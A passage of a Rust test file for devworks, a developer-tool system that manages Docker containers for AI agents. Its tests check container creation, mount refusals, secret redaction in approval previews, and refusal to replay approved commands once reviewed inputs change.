    let environment = [("DW_TEST_VALUE".into(), "hello-native".into())];
    let env_writer = NativeRegistryAuth::new(fx.h.root.join("container-auth")).unwrap();
    let env_session = env_writer.prepare_workload(&environment).unwrap();
    let create_args = backend
        .create(&CreatePlan {
            name: &name,
            image: QUALIFIED_IMAGE,
            labels: &labels,
            mounts: &[],
            ports: &[],
            environment: &environment,
            env_file: Some(env_session.path()),
            command: &command,
        })
        .unwrap();
    assert!(!create_args.iter().any(|arg| arg.contains("hello-native")));
    let spec = bound_spec(&bindings, backend, create_args, None).unwrap();
    let created = runner
        .run(&context, None, spec, Duration::from_secs(10), 16_384, &[])
        .unwrap();
    assert_eq!(created.exit_code, Some(0));
    run(backend.start(&name).unwrap());
    let output = run(backend
        .exec(
            &name,
            &["printenv".into(), "DW_TEST_VALUE".into()],
            &[],
            None,
        )
        .unwrap());
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        "hello-native"
    );
    let inspected = run(backend.inspect(&name).unwrap());
    let observed = parse_container_inspect(backend, &inspected.stdout).unwrap();
    assert!(ownership_matches(
        &observed.labels,
        "operation-a",
        "project-a",
        "Agent"
    ));
    let native_id =
        verified_lifecycle_target(backend, &observed, "operation-a", "project-a", "Agent").unwrap();
    assert_eq!(native_id.len(), 64);
    run(backend.logs(&name).unwrap());
    run(backend.stop(&name).unwrap());
}

#[test]
#[ignore = "requires a separately supplied Docker engine; pulls QUALIFIED_IMAGE"]
fn native_docker_build_uses_artifact_bytes_on_stdin_and_registered_context() {
    let _serial = serial();
    let fx = Fx::new();
    let path = std::env::var_os("DEVWORKS_TEST_DOCKER_PATH")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("/usr/local/bin/docker"));
    let tag = format!("dw-native-build-{}:test", std::process::id());
    struct Cleanup {
        path: PathBuf,
        tag: String,
    }
    impl Drop for Cleanup {
        fn drop(&mut self) {
            let _ = std::process::Command::new(&self.path)
                .args(["image", "rm", &self.tag])
                .output();
        }
    }
    let _cleanup = Cleanup {
        path: path.clone(),
        tag: tag.clone(),
    };
    let scratch = Scratch::new("container-build");
    let root_path = scratch.0.canonicalize().unwrap();
    let context = root_path.join("context");
    std::fs::create_dir_all(&context).unwrap();
    let project = project("project-a");
    let bindings = ToolBindings::new(
        [RegisteredExecutable {
            id: id("docker"),
            path,
        }],
        [
            devworks_core::services::process::tools::RegisteredWorkingRoot {
                id: id("build-root"),
                project: Some(project.clone()),
                path: root_path,
            },
        ],
    )
    .unwrap();
    let resolved = bindings
        .resolve_registered_path(
            &devworks_core::protocol::records::RegisteredPath {
                root_id: id("build-root"),
                relative: devworks_core::protocol::support::RelativePath("context".into()),
            },
            Some(&project),
        )
        .unwrap();
    let runner = ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    );
    let mut spec = bound_spec(
        &bindings,
        ContainerBackend::Docker,
        ContainerBackend::Docker
            .build("-", &tag, resolved.to_str().unwrap())
            .unwrap(),
        None,
    )
    .unwrap();
    spec.stdin = Some(format!("FROM {QUALIFIED_IMAGE}\nCMD [\"true\"]\n").into_bytes());
    let result = runner
        .run(
            &fx.agent("agent-a", "project-a", "s-a"),
            None,
            spec,
            Duration::from_secs(60),
            65_536,
            &[],
        )
        .unwrap();
    assert_eq!(
        result.exit_code,
        Some(0),
        "{}",
        String::from_utf8_lossy(&result.stderr)
    );
}

#[test]
fn container_create_receipt_atomically_records_ownership_before_effect_delivery() {
    let _serial = serial();
    let mut fx = Fx::new();
    let runner = Arc::new(ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    ));
    let service = Arc::new(
        ContainerService::new(
            fx.store.clone(),
            runner,
            ToolBindings::default(),
            HostPlatform {
                os: std::env::consts::OS,
                arch: std::env::consts::ARCH,
                macos_major: 0,
            },
            fx.h.ids.clone(),
        )
        .with_resources(fx.svc.clone()),
    );
    fx.cases = fx.cases.with_containers(service.clone());
    let context = fx.agent("agent-a", "project-a", "s-a");
    let socket = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let host_port = socket.local_addr().unwrap().port();
    drop(socket);
    let reply = fx.command_keyed(
        &context,
        "containers.create",
        "container-create-1",
        json!({"spec":{"engineId":"docker","projectId":"project-a","image":"alpine:latest",
            "command":[],"mounts":[],"ports":[{"containerPort":8080,"hostPort":host_port,"protocol":"Tcp"}],"environment":[],"resourceIds":[]}}),
        Some(1),
    );
    let operation = match recorded(reply).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected durable create intent: {other:?}"),
    };
    let containers = fx.read(|snapshot| {
        snapshot
            .resources()
            .containers(&ContainerFilter::Project(project("project-a")), None, 10)
    });
    assert_eq!(containers.len(), 1);
    assert_eq!(containers[0].phase, ContainerPhase::Creating);
    assert_eq!(containers[0].create_operation_id, operation);
    assert_eq!(containers[0].owner_kind, "Agent");
    assert_eq!(containers[0].root_id, Some(root("root-a")));
    let deliveries = fx.read(|snapshot| {
        snapshot.queue().deliveries(
            &DeliveryFilter {
                consumer: Some("container_effects".into()),
                operation_id: Some(operation.clone()),
            },
            None,
            10,
        )
    });
    assert_eq!(deliveries.entries.len(), 1);
    assert_eq!(containers[0].resource_lease_ids.len(), 1);
    fx.h.sql(&format!(
        "UPDATE operations SET state='CancelledBeforeDispatch',revision=revision+1 WHERE id='{}'",
        operation.0.as_str()
    ));
    let report = service.shutdown_agent_work(Duration::from_secs(1));
    assert!(report.read_error.is_none(), "{report:?}");
    assert!(report.uncertain.is_empty());
    let failed = fx
        .read(|snapshot| snapshot.resources().container(&containers[0].id))
        .unwrap();
    assert_eq!(failed.phase, ContainerPhase::Failed);
    for lease in &failed.resource_lease_ids {
        assert_eq!(
            fx.read(|snapshot| snapshot.resources().lease(lease))
                .unwrap()
                .phase,
            LeasePhase::Released
        );
    }
}

#[test]
fn agent_container_create_refuses_dot_directory_mounts_and_keeps_the_request() {
    let _serial = serial();
    let mut fx = Fx::new();
    let runner = Arc::new(ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    ));
    let service = Arc::new(
        ContainerService::new(
            fx.store.clone(),
            runner,
            ToolBindings::default(),
            HostPlatform {
                os: std::env::consts::OS,
                arch: std::env::consts::ARCH,
                macos_major: 0,
            },
            fx.h.ids.clone(),
        )
        .with_resources(fx.svc.clone()),
    );
    fx.cases = fx.cases.with_containers(service.clone());
    std::fs::create_dir_all(fx.h.root.join(".git").join("hooks")).unwrap();
    std::fs::create_dir_all(fx.h.root.join("dw188-src")).unwrap();
    let repository_root = fx.h.root.canonicalize().unwrap();
    fx.write(move |tx| {
        let now = tx.now_ms();
        tx.projects().insert_repository(&StoredRepository {
            id: id("mount-repo"),
            location: repository_root.to_string_lossy().into_owned(),
            name: "Mount repository".into(),
            remote_url: None,
            primary: true,
            lifecycle: "Active".into(),
            languages: Vec::new(),
            revision: 1,
            registered_at_ms: now,
        })?;
        tx.projects()
            .set_members(&project("project-a"), &[id("mount-repo")])
    });
    let context = fx.agent("agent-a", "project-a", "s-a");
    for (key, relative, read_only) in [
        ("dot-git-ro", ".git", true),
        ("dot-git-rw", ".git", false),
        ("dot-other", ".dw188-hidden", false),
    ] {
        let reply = fx.command_keyed(
            &context,
            "containers.create",
            key,
            json!({"spec":{"engineId":"docker","projectId":"project-a","image":"alpine:latest",
                "command":[],"mounts":[{"source":{"rootId":"mount-repo","relative":relative},
                    "destination":"/mnt","readOnly":read_only}],
                "ports":[],"environment":[],"resourceIds":[]}}),
            Some(1),
        );
        let operation_id = match recorded(reply).0 {
            DomainDecision::Accepted { operation_id } => operation_id,
            other => panic!("the request is recorded and refused at the mount: {other:?}"),
        };
        let operation = fx
            .read(|snapshot| snapshot.operations().operation(&operation_id))
            .unwrap();
        assert!(
            matches!(
                service.execute_effect(&operation, &fx.authority()),
                ContainerEffectOutcome::Failed(reason) if reason.contains("not safely registered")
            ),
            "{relative} read_only={read_only}"
        );
    }
    // An ordinary child passes the mount check; it fails later only because no engine
    // executable is registered here, never with the mount refusal.
    let reply = fx.command_keyed(
        &context,
        "containers.create",
        "ordinary-child",
        json!({"spec":{"engineId":"docker","projectId":"project-a","image":"alpine:latest",
            "command":[],"mounts":[{"source":{"rootId":"mount-repo","relative":"dw188-src"},
                "destination":"/mnt","readOnly":false}],
            "ports":[],"environment":[],"resourceIds":[]}}),
        Some(1),
    );
    let operation_id = match recorded(reply).0 {
        DomainDecision::Accepted { operation_id } => operation_id,
        other => panic!("expected accepted create: {other:?}"),
    };
    let operation = fx
        .read(|snapshot| snapshot.operations().operation(&operation_id))
        .unwrap();
    assert!(!matches!(
        service.execute_effect(&operation, &fx.authority()),
        ContainerEffectOutcome::Failed(reason) if reason.contains("not safely registered")
    ));
}

/// The approval a person gives for an agent's `containers.create` shows every mount source with
/// its host path and read-only flag, every published port with its bind address, and the image.
#[test]
fn agent_container_create_approval_preview_lists_mounts_ports_and_image() {
    use devworks_core::ports::Preparation;
    use devworks_core::services::approvals::SavedOperationOwners;
    use devworks_core::services::approvals::owner_preview::NativeOwnerPreviews;
    use devworks_core::services::approvals::requests;
    use devworks_core::services::kernel::Failure;
    let _serial = serial();
    let fx = Fx::new();
    let runner = Arc::new(ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    ));
    let service = Arc::new(ContainerService::new(
        fx.store.clone(),
        runner,
        ToolBindings::default(),
        HostPlatform {
            os: std::env::consts::OS,
            arch: std::env::consts::ARCH,
            macos_major: 0,
        },
        fx.h.ids.clone(),
    ));
    for child in ["src", "data", ".git"] {
        std::fs::create_dir_all(fx.h.root.join(child)).unwrap();
    }
    let repository_root = fx.h.root.canonicalize().unwrap();
    let location = repository_root.to_string_lossy().into_owned();
    fx.write(move |tx| {
        let now = tx.now_ms();
        tx.projects().insert_repository(&StoredRepository {
            id: id("mount-repo"),
            location,
            name: "Mount repository".into(),
            remote_url: None,
            primary: true,
            lifecycle: "Active".into(),
            languages: Vec::new(),
            revision: 1,
            registered_at_ms: now,
        })?;
        tx.projects()
            .set_members(&project("project-a"), &[id("mount-repo")])
    });
    let owners = Arc::new(NativeOwnerPreviews::default().register(service));
    assert!(owners.supports("containers.create"));
    let context = fx.agent("agent-a", "project-a", "s-a");
    let spec = |relative: &str| {
        json!({"spec":{"engineId":"docker","projectId":"project-a","image":"alpine:3.20",
            "command":["sh","-c","serve"],
            "mounts":[
                {"source":{"rootId":"mount-repo","relative":relative},"destination":"/src","readOnly":true},
                {"source":{"rootId":"mount-repo","relative":"data"},"destination":"/data","readOnly":false}],
            "ports":[
                {"containerPort":80,"hostPort":8080,"protocol":"Tcp"},
                {"containerPort":53,"hostPort":5353,"protocol":"Udp","exposeBeyondLoopback":true}],
            "environment":[],"resourceIds":[]}})
    };
    let request = requests::decode("containers.create", 8, &spec("src"), true).unwrap();
    let env = Preparation::new(&*fx.store, None, None);
    let preview = owners.prepare(&context, &request, &env).unwrap();
    let reviewed = &preview.reviewed;
    assert_eq!(reviewed["image"], "alpine:3.20");
    assert_eq!(reviewed["command"], json!(["sh", "-c", "serve"]));
    assert_eq!(
        reviewed["mounts"],
        json!([
            {"source":{"rootId":"mount-repo","relative":"src"},
             "hostPath":repository_root.join("src").to_string_lossy(),
             "destination":"/src","readOnly":true},
            {"source":{"rootId":"mount-repo","relative":"data"},
             "hostPath":repository_root.join("data").to_string_lossy(),
             "destination":"/data","readOnly":false}
        ])
    );
    assert_eq!(
        reviewed["ports"],
        json!([
            {"hostPort":8080,"containerPort":80,"protocol":"tcp",
             "exposeBeyondLoopback":false,"bindAddress":"127.0.0.1"},
            {"hostPort":5353,"containerPort":53,"protocol":"udp",
             "exposeBeyondLoopback":true,"bindAddress":"all host interfaces"}
        ])
    );
    assert!(
        preview.summary.contains("alpine:3.20"),
        "{}",
        preview.summary
    );
    assert!(
        preview.summary.contains("1 on all host interfaces"),
        "{}",
        preview.summary
    );

    // The deciding transaction accepts the same preview and refuses it once a mount repository
    // moves, so the person never approves a source other than the one shown.
    let validate = |preview: devworks_core::services::approvals::OwnerPreview| {
        let (owners, context, input) = (owners.clone(), context.clone(), spec("src"));
        fx.write(move |tx| {
            let request = requests::decode("containers.create", 8, &input, true).unwrap();
            Ok(match owners.validate(tx, &context, &request, &preview) {
                Ok(()) => None,
                Err(Failure::Refused(r)) => Some(format!("{:?}", r.code)),
                Err(Failure::Storage(e)) => return Err(e),
            })
        })
    };
    assert_eq!(validate(preview.clone()), None);
    fx.h.sql("UPDATE repositories SET revision=revision+1 WHERE id='mount-repo'");
    assert_eq!(validate(preview), Some("SourceChanged".into()));

    // A source dispatch would refuse (DW-188 dot-directories) is refused before anyone is asked.
    let request = requests::decode("containers.create", 8, &spec(".git"), true).unwrap();
    match owners.prepare(&context, &request, &env) {
        Err(Failure::Refused(refusal)) => {
            assert_eq!(
                refusal.code,
                devworks_core::protocol::DomainErrorCode::InvalidArgument
            );
            assert_eq!(refusal.target_kind, "container_mount_source");
        }
        other => panic!("expected a typed mount refusal: {other:?}"),
    }
}

/// An approved create is readmitted only while its project and mount repositories are still the
/// ones the person reviewed; the replay keeps the exact approved request digest.
#[test]
fn approved_container_create_replays_only_while_its_reviewed_mounts_are_unchanged() {
    use devworks_core::services::approvals::owner_preview::NativeOwnerPreviews;
    use devworks_core::services::approvals::{
        ApprovalCatalog, ApprovalService, ResumePreparation, requests,
    };
    use devworks_core::services::runs::ControlService;
    let _serial = serial();
    let mut fx = Fx::new();
    let runner = Arc::new(ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    ));
    let service = Arc::new(
        ContainerService::new(
            fx.store.clone(),
            runner,
            ToolBindings::default(),
            HostPlatform {
                os: std::env::consts::OS,
                arch: std::env::consts::ARCH,
                macos_major: 0,
            },
            fx.h.ids.clone(),
        )
        .with_resources(fx.svc.clone()),
    );
    std::fs::create_dir_all(fx.h.root.join("src")).unwrap();
    let location =
        fx.h.root
            .canonicalize()
            .unwrap()
            .to_string_lossy()
            .into_owned();
    fx.write(move |tx| {
        let now = tx.now_ms();
        tx.projects().insert_repository(&StoredRepository {
            id: id("mount-repo"),
            location,
            name: "Mount repository".into(),
            remote_url: None,
            primary: true,
            lifecycle: "Active".into(),
            languages: Vec::new(),
            revision: 1,
            registered_at_ms: now,
        })?;
        tx.projects()
            .set_members(&project("project-a"), &[id("mount-repo")])
    });
    fx.cases = fx.cases.clone().with_containers(service.clone());
    let approvals = Arc::new(
        ApprovalService::new(
            fx.h.ids.clone(),
            fx.h.clock.clone(),
            Arc::new(devworks_core::authority::HostRoles {
                store: fx.store.clone(),
            }),
            Arc::new(ControlService::new(fx.h.ids.clone())),
        )
        .with_catalog(ApprovalCatalog::qualified(&fx.cases))
        .with_owners(Arc::new(NativeOwnerPreviews::default().register(service))),
    );
    fx.cases = fx.cases.clone().with_approvals(approvals.clone());
    // Project work outside a feature root, so no run-control hold applies to the replay.
    let agent = fx
        .ctx("agent-a", PrincipalKind::Agent, Some("project-a"))
        .with_session(id("s-a"));
    let human = fx.ctx("user-a", PrincipalKind::Human, Some("project-a"));
    let project_revision = fx
        .read(|s| s.projects().project(&project("project-a")))
        .unwrap()
        .revision;
    // The agent proposes, the person approves, and the approved command is readied for replay.
    let approve = |key: &str, host_port: u16| {
        let input = json!({"spec":{"engineId":"docker","projectId":"project-a","image":"alpine:3.20",
            "command":[],"mounts":[{"source":{"rootId":"mount-repo","relative":"src"},
                "destination":"/src","readOnly":true}],
            "ports":[{"containerPort":80,"hostPort":host_port,"protocol":"Tcp"}],
            "environment":[],"resourceIds":[]}});
        let digest = requests::decode("containers.create", 8, &input, true)
            .unwrap()
            .fingerprint
            .as_str()
            .to_owned();
        let proposed = fx.command_keyed(
            &agent,
            "approvals.propose",
            &format!("propose-{key}"),
            json!({"scope":{"kind":"Project","projectId":"project-a"},
                "operationKind":"containers.create",
                "target":{"id":"project-a","revision":project_revision.to_string()},
                "contentDigest":digest,"summary":"Create a container",
                "payload":{"kind":"SavedOperation","schemaRevision":"8","input":input}}),
            Some(3),
        );
        let p = match recorded(proposed).0 {
            DomainDecision::Applied { result } => {
                serde_json::to_value(result).unwrap()["value"].clone()
            }
            other => panic!("expected a staged approval: {other:?}"),
        };
        assert_eq!(p["reviewedContent"]["mounts"][0]["readOnly"], true);
        assert_eq!(p["reviewedContent"]["ports"][0]["bindAddress"], "127.0.0.1");
        assert_eq!(p["reviewedContent"]["image"], "alpine:3.20");
        let decision = json!({"proposalId":p["id"],"expectedRevision":p["revision"],
            "contentDigest":p["contentDigest"],"decision":"Approve","rationale":"Reviewed mounts"});
        let typed = serde_json::from_value(decision.clone()).unwrap();
        let trusted = HostIngress::new(&*fx.store)
            .human_decision_context(&human, &typed)
            .unwrap();
        let approved = fx.command_keyed(
            &trusted,
            "approvals.record_human_decision",
            &format!("approve-{key}"),
            decision,
            Some(3),
        );
        assert!(
            matches!(recorded(approved).0, DomainDecision::Applied { .. }),
            "approval recorded"
        );
        let approval_id = serde_json::from_value(p["id"].clone()).unwrap();
        match approvals.prepare_resume(&*fx.store, &approval_id).unwrap() {
            ResumePreparation::Ready(command) => (command, digest),
            ResumePreparation::Waiting { reason } => panic!("approved create waits: {reason}"),
            ResumePreparation::Terminal => panic!("approved create has no pending resume"),
        }
    };
    let replay = |command: &devworks_core::services::approvals::ApprovedCommand| {
        let authority = fx.authority();
        let gateway = Gateway {
            authority: &authority,
            store: &*fx.store,
            ids: &*fx.h.ids,
        };
        fx.cases
            .command(
                &gateway,
                &command.context,
                &command.operation,
                &command.frame,
            )
            .unwrap()
    };

    let (unchanged, digest) = approve("unchanged", 18080);
    match replay(&unchanged) {
        CommandReply::Recorded { receipt, .. } => {
            assert_eq!(receipt.request_digest.as_str(), digest);
            assert!(
                matches!(receipt.decision, DomainDecision::Accepted { .. }),
                "{:?}",
                receipt.decision
            );
        }
        other => panic!("{other:?}"),
    }

    let (moved, _) = approve("moved", 18081);
    fx.h.sql("UPDATE repositories SET revision=revision+1 WHERE id='mount-repo'");
    match recorded(replay(&moved)).0 {
        DomainDecision::Refused { fault } => {
            assert_eq!(
                fault.code,
                devworks_core::protocol::DomainErrorCode::SourceChanged
            )
        }
        other => panic!("a changed mount repository must refuse the approved replay: {other:?}"),
    }
}

/// An agent's `containers.build`, `pull`, `start` and `exec` under the Project profile are
/// proposed with an owner preview that lists what a person needs to judge each one, replay with
/// the exact approved digest, and are refused when a bound input changed after approval.
#[test]
fn approved_container_build_pull_start_and_exec_review_replay_and_refuse_changes() {
    use devworks_core::services::approvals::owner_preview::NativeOwnerPreviews;
    use devworks_core::services::approvals::{
        ApprovalCatalog, ApprovalService, ApprovedCommand, ResumePreparation, SavedOperationOwners,
        requests,
    };
    use devworks_core::services::runs::ControlService;
    let _serial = serial();
    let mut fx = Fx::new();
    let artifacts = Arc::new(ArtifactService::new(
        Arc::new(NativeArtifactFiles::new(
            fx.h.root.clone(),
            fx.h.root.join("cache"),
        )),
        Arc::new(HostArtifactSources::new(
            fx.h.clock.clone(),
            fx.h.ids.clone(),
        )),
        Arc::new(NativeFilesystem::default()),
        fx.h.clock.clone(),
        fx.h.ids.clone(),
    ));
    let runner = Arc::new(ContainerRunner::new(
        Arc::new(fx.supervisor()),
        Arc::new(NativeFilesystem::default()),
        ProtectedRoots::new(Vec::new(), Vec::new(), None),
    ));
    let service = Arc::new(
        ContainerService::new(
            fx.store.clone(),
            runner,
            ToolBindings::default(),
            HostPlatform {
                os: std::env::consts::OS,
                arch: std::env::consts::ARCH,
                macos_major: 0,
            },
            fx.h.ids.clone(),
        )
        .with_resources(fx.svc.clone())
        .with_artifacts(artifacts.clone()),
    );
    std::fs::create_dir_all(fx.h.root.join("ctx")).unwrap();
    let repository_root = fx.h.root.canonicalize().unwrap();
    let location = repository_root.to_string_lossy().into_owned();
    fx.write(move |tx| {
        let now = tx.now_ms();
        tx.projects().insert_repository(&StoredRepository {
            id: id("build-repo"),
            location,
            name: "Build repository".into(),
            remote_url: None,
            primary: true,
            lifecycle: "Active".into(),
            languages: Vec::new(),
            revision: 1,
            registered_at_ms: now,
        })?;
        tx.projects()
            .set_members(&project("project-a"), &[id("build-repo")])
    });
    fx.cases = fx.cases.clone().with_containers(service.clone());
    let owners = Arc::new(NativeOwnerPreviews::default().register(service.clone()));
    for operation in [
        "containers.build",
        "containers.pull",
        "containers.start",
        "containers.exec",
    ] {
        assert!(owners.supports(operation), "{operation}");
    }
    let approvals = Arc::new(
        ApprovalService::new(
            fx.h.ids.clone(),
            fx.h.clock.clone(),
            Arc::new(devworks_core::authority::HostRoles {
                store: fx.store.clone(),
            }),
            Arc::new(ControlService::new(fx.h.ids.clone())),
        )
        .with_catalog(ApprovalCatalog::qualified(&fx.cases))
        .with_owners(owners),
    );
    fx.cases = fx.cases.clone().with_approvals(approvals.clone());
    // Project work outside a feature root, so no run-control hold applies to the replay.
    let agent = fx
        .ctx("agent-a", PrincipalKind::Agent, Some("project-a"))
        .with_session(id("s-a"));
    let human = fx.ctx("user-a", PrincipalKind::Human, Some("project-a"));
    let (dockerfile, ()) = artifacts
        .publish_observed(
            &*fx.store,
            &agent,
            &Authorization::direct(),
            Observed {
                project: Some(project("project-a")),
                title: "Dockerfile".into(),
                media_type: "text/plain".into(),
                tags: vec!["container".into()],
                source: json!({"kind":"ContainerDefinition"}),
                actor_audience: false,
            },
            b"FROM alpine:3.20\nRUN echo built\n",
            |_, _| Ok(()),
        )
        .unwrap();
    // Owned containers for the agent: one per start and exec case. A row is recorded as a
    // creation intent and then moved to the phase the case needs, still at revision 1.
    let container = |container: &'static str, phase: ContainerPhase| {
        fx.write(move |tx| {
            let now = tx.now_ms();
            tx.resources().insert_container(&StoredContainer {
                id: id(container),
                engine: "docker".into(),
                phase: ContainerPhase::Creating,
                image: "alpine:3.20".into(),
                actor: actor("agent-a"),
                owner_kind: "Agent".into(),
                session_id: Some(id("s-a")),
                project_id: project("project-a"),
                root_id: None,
                assignment_id: None,
                create_operation_id: devworks_core::protocol::OperationId(id(&format!(
                    "op-{container}"
                ))),
                last_operation_id: devworks_core::protocol::OperationId(id(&format!(
                    "op-{container}"
                ))),
                resource_lease_ids: Vec::new(),
                detail: None,
                revision: 1,
                created_at_ms: now,
                updated_at_ms: now,
            })
        });
        fx.h.sql(&format!(
            "UPDATE owned_containers SET state='{phase:?}' WHERE id='{container}'"
        ));
    };
    for (name, phase) in [
        ("c-start", ContainerPhase::Created),
        ("c-start-changed", ContainerPhase::Created),
        ("c-exec", ContainerPhase::Running),
        ("c-exec-changed", ContainerPhase::Running),
    ] {
        container(name, phase);
    }
    let project_revision = || {
        fx.read(|s| s.projects().project(&project("project-a")))
            .unwrap()
            .revision
    };
    // The agent proposes, the person approves, and the approved command is readied for replay.
    // Returns the staged proposal, the approved command and the approved request digest.
    let propose = |key: &str, operation: &str, input: &Value, target: (&str, i64)| {
        // Build, pull, start and exec each have schema revision 1.
        let digest = requests::decode(operation, 1, input, true)
            .unwrap_or_else(|e| panic!("{operation}: {e:?}: {input}"))
            .fingerprint
            .as_str()
            .to_owned();
        let proposed = fx.command_keyed(
            &agent,
            "approvals.propose",
            &format!("propose-{key}"),
            json!({"scope":{"kind":"Project","projectId":"project-a"},
                "operationKind":operation,
                "target":{"id":target.0,"revision":target.1.to_string()},
                "contentDigest":digest,"summary":"Run a container operation",
                "payload":{"kind":"SavedOperation","schemaRevision":"1","input":input}}),
            Some(3),
        );
        let p = match recorded(proposed).0 {
            DomainDecision::Applied { result } => {
                serde_json::to_value(result).unwrap()["value"].clone()
            }
            other => panic!("{operation}: expected a staged approval: {other:?}"),
        };
        (p, digest)
    };
    let approve = |key: &str, p: &Value| {
        let decision = json!({"proposalId":p["id"],"expectedRevision":p["revision"],
            "contentDigest":p["contentDigest"],"decision":"Approve","rationale":"Reviewed"});
        let typed = serde_json::from_value(decision.clone()).unwrap();
        let trusted = HostIngress::new(&*fx.store)
            .human_decision_context(&human, &typed)
            .unwrap();
        recorded(fx.command_keyed(
            &trusted,
            "approvals.record_human_decision",
            &format!("approve-{key}"),
            decision,
            Some(3),
        ))
        .0
    };
    let ready = |p: &Value| {
        let approval_id = serde_json::from_value(p["id"].clone()).unwrap();
        match approvals.prepare_resume(&*fx.store, &approval_id).unwrap() {
            ResumePreparation::Ready(command) => command,
            ResumePreparation::Waiting { reason } => panic!("approved command waits: {reason}"),
            ResumePreparation::Terminal => panic!("approved command has no pending resume"),
        }
    };
    let replay = |command: &ApprovedCommand| {
        let authority = fx.authority();
        let gateway = Gateway {
            authority: &authority,
            store: &*fx.store,
            ids: &*fx.h.ids,
        };
        fx.cases
            .command(
                &gateway,
                &command.context,
                &command.operation,
                &command.frame,
            )
            .unwrap()
    };
    let build = |tag: &str| {
        json!({"engineId":"docker","projectId":"project-a",
            "context":{"rootId":"build-repo","relative":"ctx"},
            "definition":dockerfile,"tag":tag})
    };
    let pull = |image: &str| json!({"engineId":"docker","image":image});
    let start = |container: &str| json!({"containerId":container,"expectedRevision":"1"});
    let exec = |container: &str| {
        json!({"containerId":container,"expectedRevision":"1","command":["sh","-c","make test"],
            "environment":[{"name":"API_TOKEN","value":"s3cr3t-value-1234"},{"name":"MODE","value":"fast"}],
            "timeoutMs":"60000"})
    };

    // AC1: each proposal is accepted with a preview of its key inputs, and the approved request
    // replays with the approved digest.
    let host_ctx = repository_root.join("ctx").to_string_lossy().into_owned();
    let cases: Vec<(&str, &str, Value, (String, i64))> = vec![
        (
            "build",
            "containers.build",
            build("app:1"),
            ("project-a".into(), project_revision()),
        ),
        (
            "pull",
            "containers.pull",
            pull("ghcr.io/acme/tool:1"),
            ("project-a".into(), project_revision()),
        ),
        (
            "start",
            "containers.start",
            start("c-start"),
            ("c-start".into(), 1),
        ),
        (
            "exec",
            "containers.exec",
            exec("c-exec"),
            ("c-exec".into(), 1),
        ),
    ];
    for (key, operation, input, (target, revision)) in &cases {
        let (p, digest) = propose(key, operation, input, (target, *revision));
        let reviewed = &p["reviewedContent"];
        match *key {
            "build" => {
                assert_eq!(reviewed["context"]["hostPath"], host_ctx);
                assert_eq!(reviewed["definition"]["sha256"], dockerfile.sha256.as_str());
                assert_eq!(reviewed["definition"]["byteLength"], "32");
                assert!(
                    reviewed["definition"]["text"]
                        .as_str()
                        .unwrap()
                        .contains("FROM alpine:3.20"),
                    "{reviewed}"
                );
                assert_eq!(reviewed["tag"], "app:1");
            }
            "pull" => {
                assert_eq!(reviewed["image"], "ghcr.io/acme/tool:1");
                assert_eq!(reviewed["registry"], "ghcr.io");
            }
            "start" => {
                assert_eq!(reviewed["container"]["image"], "alpine:3.20");
                assert_eq!(reviewed["container"]["phase"], "Created");
                assert_eq!(reviewed["container"]["owner"]["actor"], "agent-a");
                assert_eq!(reviewed["container"]["owner"]["sessionId"], "s-a");
            }
            "exec" => {
                assert_eq!(reviewed["command"], json!(["sh", "-c", "make test"]));
                assert_eq!(reviewed["container"]["image"], "alpine:3.20");
                assert_eq!(reviewed["workingDirectory"], "container default");
                // A credential-looking value is never shown; an ordinary one is.
                assert_eq!(
                    reviewed["environment"],
                    json!([{"name":"API_TOKEN","value":"[REDACTED]","credentialRef":null},
                        {"name":"MODE","value":"fast","credentialRef":null}])
                );
                // Neither the proposal nor its inspection (what the desktop approval detail
                // shows) carries the secret, in the reviewed content or the saved payload; the
                // payload keeps the variable and an ordinary value.
                let inspected = serde_json::to_value(result(fx.query_at(
                    &human,
                    "approvals.inspect",
                    json!({"proposalId":p["id"]}),
                    Some(3),
                )))
                .unwrap()["value"]
                    .clone();
                for (what, shown) in [("proposal", &p), ("inspection", &inspected)] {
                    assert!(
                        !shown.to_string().contains("s3cr3t-value-1234"),
                        "{what}: {shown}"
                    );
                    // An argv with no secret is shown exactly.
                    assert_eq!(
                        shown["payload"]["input"]["command"],
                        json!(["sh", "-c", "make test"]),
                        "{what}"
                    );
                    assert_eq!(
                        shown["payload"]["input"]["environment"],
                        json!([{"name":"API_TOKEN","value":"[REDACTED]"},
                            {"name":"MODE","value":"fast"}]),
                        "{what}"
                    );
                }
            }
            _ => unreachable!(),
        }
        assert!(
            matches!(approve(key, &p), DomainDecision::Applied { .. }),
            "{operation}: approval recorded"
        );
        match replay(&ready(&p)) {
            CommandReply::Recorded { receipt, .. } => {
                assert_eq!(receipt.request_digest.as_str(), digest, "{operation}");
                assert!(
                    matches!(receipt.decision, DomainDecision::Accepted { .. }),
                    "{operation}: {:?}",
                    receipt.decision
                );
            }
            other => panic!("{operation}: {other:?}"),
        }
    }

    // AC2: an input bound by the review that changes between approval and replay refuses the
    // replay. Each case is approved first, then changed.
    let changes: Vec<(&str, &str, Value, &str)> = vec![
        (
            "build-changed",
            "containers.build",
            build("app:2"),
            "UPDATE repositories SET revision=revision+1 WHERE id='build-repo'",
        ),
        (
            "pull-changed",
            "containers.pull",
            pull("ghcr.io/acme/tool:2"),
            "UPDATE projects SET scope_revision=scope_revision+1 WHERE id='project-a'",
        ),
        (
            "start-changed",
            "containers.start",
            start("c-start-changed"),
            "UPDATE owned_containers SET image='alpine:other' WHERE id='c-start-changed'",
        ),
        (
            "exec-changed",
            "containers.exec",
            exec("c-exec-changed"),
            "UPDATE owned_containers SET session_id='s-other' WHERE id='c-exec-changed'",
        ),
    ];
    for (key, operation, input, change) in &changes {
        let target = match input.get("containerId") {
